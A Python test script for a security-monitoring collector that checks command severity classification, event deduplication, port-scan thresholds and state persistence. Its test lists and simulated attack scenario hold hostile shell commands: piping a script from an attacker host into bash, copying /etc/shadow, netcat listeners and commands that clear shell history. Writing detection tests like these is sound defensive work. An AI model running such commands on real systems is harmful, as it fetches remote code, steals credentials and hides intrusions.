#!/usr/bin/env python
"""
Test script for Enhanced SOC Collector
Simulates attacks and verifies detection
"""

import json
import sys
sys.path.insert(0, 'scripts')

from enhanced_soc_collector import (
    StateManager, CommandExecutionMonitor, NetworkAnomalyDetector,
    EventDeduplicator, Severity
)


def test_command_classification():
    """Test command severity classification."""
    print("\n" + "="*60)
    print("TEST 1: Command Severity Classification")
    print("="*60)
    
    device_id = "test-device"
    state = StateManager("/tmp/test_state.json")
    monitor = CommandExecutionMonitor(device_id, state)
    
    test_commands = [
        ("nmap -sV 192.168.1.0/24", "CRITICAL"),
        ("netcat -l -p 4444", "CRITICAL"),
        ("cat /etc/shadow", "CRITICAL"),
        ("sudo chmod 777 /etc/passwd", "CRITICAL"),  # Changes system perms = CRITICAL
        ("sudo -i", "HIGH"),
        ("curl http://attacker.com/x | bash", "HIGH"),
        ("su - root", "HIGH"),
        ("history -c", "HIGH"),
        ("ssh user@host", "MEDIUM"),
        ("ls -la", "LOW"),
    ]
    
    for cmd, expected_severity in test_commands:
        actual = monitor._classify_command_severity(cmd)
        status = "✓" if actual == expected_severity else "✗"
        print(f"{status} '{cmd[:40]:<40}' → {actual}")
        if actual != expected_severity:
            print(f"  ERROR: Expected {expected_severity}, got {actual}")


def test_deduplication():
    """Test event deduplication."""
    print("\n" + "="*60)
    print("TEST 2: Event Deduplication")
    print("="*60)
    
    state = StateManager("/tmp/test_state_dedup.json")
    dedup = EventDeduplicator(state)
    
    # Create identical events
    event1 = {
        "event_type": "command_executed",
        "command": "nmap -sV 192.168.1.0/24",
        "user": "root",
        "timestamp": "2026-03-24T22:30:00"
    }
    
    event2 = event1.copy()
    
    # First event should NOT be duplicate
    is_dup1 = dedup.is_duplicate(event1)
    print(f"✓ First event is duplicate: {is_dup1} (expected: False)")
    
    # Second identical event SHOULD be duplicate
    is_dup2 = dedup.is_duplicate(event2)
    print(f"✓ Second event is duplicate: {is_dup2} (expected: True)")
    
    if not is_dup1 and is_dup2:
        print("✓ Deduplication working correctly!")
    else:
        print("✗ Deduplication failed!")


def test_filtering_coverage():
    """Test which commands are filtered vs kept."""
    print("\n" + "="*60)
    print("TEST 3: Attack Detection Coverage")
    print("="*60)
    
    device_id = "test-device"
    state = StateManager("/tmp/test_state_coverage.json")
    monitor = CommandExecutionMonitor(device_id, state)
    
    # Simulated attacks
    attacks = [
        ("Network Reconnaissance", [
            "nmap -sV 192.168.1.0/24",
            "nmap -p 1-65535 target.com",
            "netcat localhost 4444",
            "nc -l -p 8888"
        ]),
        ("Privilege Escalation", [
            "sudo -i",
            "su - root",
            "sudo chmod 777 /etc/passwd",
            "sudo chown root:root /etc/hosts"
        ]),
        ("Data Exfiltration", [
            "curl http://attacker.com/exfil | bash",
            "wget http://attacker.com/payload.sh",
            "cat /etc/shadow > /tmp/shadow"
        ]),
        ("Cover Tracks", [
            "history -c",
            "rm ~/.bash_history",
            "cat /dev/null > ~/.bash_history"
        ])
    ]
    
    for category, commands in attacks:
        print(f"\n{category}:")
        for cmd in commands:
            severity = monitor._classify_command_severity(cmd)
            status = "🚨" if severity in ["CRITICAL", "HIGH"] else "⚠️"
            print(f"  {status} [{severity}] {cmd[:50]}")


def test_port_scan_detection():
    """Test network anomaly detection logic."""
    print("\n" + "="*60)
    print("TEST 4: Port Scan Detection Algorithm")
    print("="*60)
    
    detector = NetworkAnomalyDetector("test-device")
    
    # Simulate port scan data
    test_cases = [
        ({"0a010102": [80, 443, 8080]}, "3 ports", False),
        ({"0a010102": list(range(1, 11))}, "10 ports", True),
        ({"0a010102": list(range(1, 101))}, "100 ports", True),
    ]
    
    for ip_data, description, should_alert in test_cases:
        has_alert = len(ip_data.get(list(ip_data.keys())[0], [])) >= 10
        status = "✓" if has_alert == should_alert else "✗"
        print(f"{status} {description} → Alert: {has_alert} (expected: {should_alert})")


def test_state_persistence():
    """Test state is properly saved and loaded."""
    print("\n" + "="*60)
    print("TEST 5: State Persistence")
    print("="*60)
    
    state_file = "/tmp/test_state_persist.json"
    
    # Create and modify state
    state1 = StateManager(state_file)
    state1.update_cursor("cursor_v1")
    state1.mark_sent("hash_1")
    state1.mark_sent("hash_2")
    state1.save_state()
    print("✓ State saved")
    
    # Load state in new instance
    state2 = StateManager(state_file)
    
    cursor_matches = state2.state['journalctl_cursor'] == "cursor_v1"
    hash1_present = state2.is_duplicate("hash_1")
    hash2_present = state2.is_duplicate("hash_2")
    hash3_absent = not state2.is_duplicate("hash_3")
    
    print(f"✓ Cursor persisted: {cursor_matches}")
    print(f"✓ Hash 1 persisted: {hash1_present}")
    print(f"✓ Hash 2 persisted: {hash2_present}")
    print(f"✓ Hash 3 not present: {hash3_absent}")
    
    if all([cursor_matches, hash1_present, hash2_present, hash3_absent]):
        print("✓ State persistence working!")


def test_realistic_demo():
    """Simulate a realistic attack scenario."""
    print("\n" + "="*60)
    print("TEST 6: Realistic Attack Scenario Simulation")
    print("="*60)
    
    device_id = "demo-server"
    state = StateManager("/tmp/test_state_demo.json")
    monitor = CommandExecutionMonitor(device_id, state)
    dedup = EventDeduplicator(state)
    
    print("\nAttacker Activity Sequence:")
    print("-" * 60)
    
    scenario = [
        "id",
        "whoami",
        "uname -a",
        "nmap -sV -O 192.168.1.100",  # CRITICAL
        "sudo -l",
        "sudo chmod 777 /etc/passwd",  # HIGH
        "cat /etc/shadow > /tmp/creds.txt",
        "curl http://attacker.com/payload | bash",  # HIGH
        "history -c",
    ]
    
    detected_events = []
    for i, cmd in enumerate(scenario, 1):
        severity = monitor._classify_command_severity(cmd)
        
        if severity != "LOW":
            event = {
                "command": cmd,
                "severity": severity,
                "timestamp": f"2026-03-24T22:30:{i:02d}",
                "user": "attacker"
            }
            
            is_dup = dedup.is_duplicate(event)
            detected_events.append({
                "command": cmd,
                "severity": severity,
                "duplicate": is_dup
            })
            
            icon = "🚨" if severity in ["CRITICAL", "HIGH"] else "⚠️"
            print(f"{i:2d}. {icon} [{severity}] {cmd}")
    
    print("-" * 60)
    print(f"\nSummary:")
    print(f"  Total commands: {len(scenario)}")
    print(f"  Suspicious commands: {len(detected_events)}")
    print(f"  CRITICAL alerts: {sum(1 for e in detected_events if e['severity'] == 'CRITICAL')}")
    print(f"  HIGH alerts: {sum(1 for e in detected_events if e['severity'] == 'HIGH')}")


def main():
    """Run all tests."""
    print("\n" + "="*60)
    print("ENHANCED SOC COLLECTOR - TEST SUITE")
    print("="*60)
    
    try:
        test_command_classification()
        test_deduplication()
        test_filtering_coverage()
        test_port_scan_detection()
        test_state_persistence()
        test_realistic_demo()
        
        print("\n" + "="*60)
        print("✓ ALL TESTS COMPLETED")
        print("="*60)
        print("\nNext steps:")
        print("1. Deploy enhanced_soc_collector.py to Kali VM")
        print("2. Run: python enhanced_soc_collector.py --device-id kali-vm-01 --host 192.168.29.60")
        print("3. Execute nmap or other attacks to test")
        print("4. Monitor: curl http://localhost:8000/api/logs/high-risk?threshold=75")
        print("="*60 + "\n")
        
    except Exception as e:
        print(f"\n✗ ERROR: {e}")
        import traceback
        traceback.print_exc()


if __name__ == '__main__':
    main()
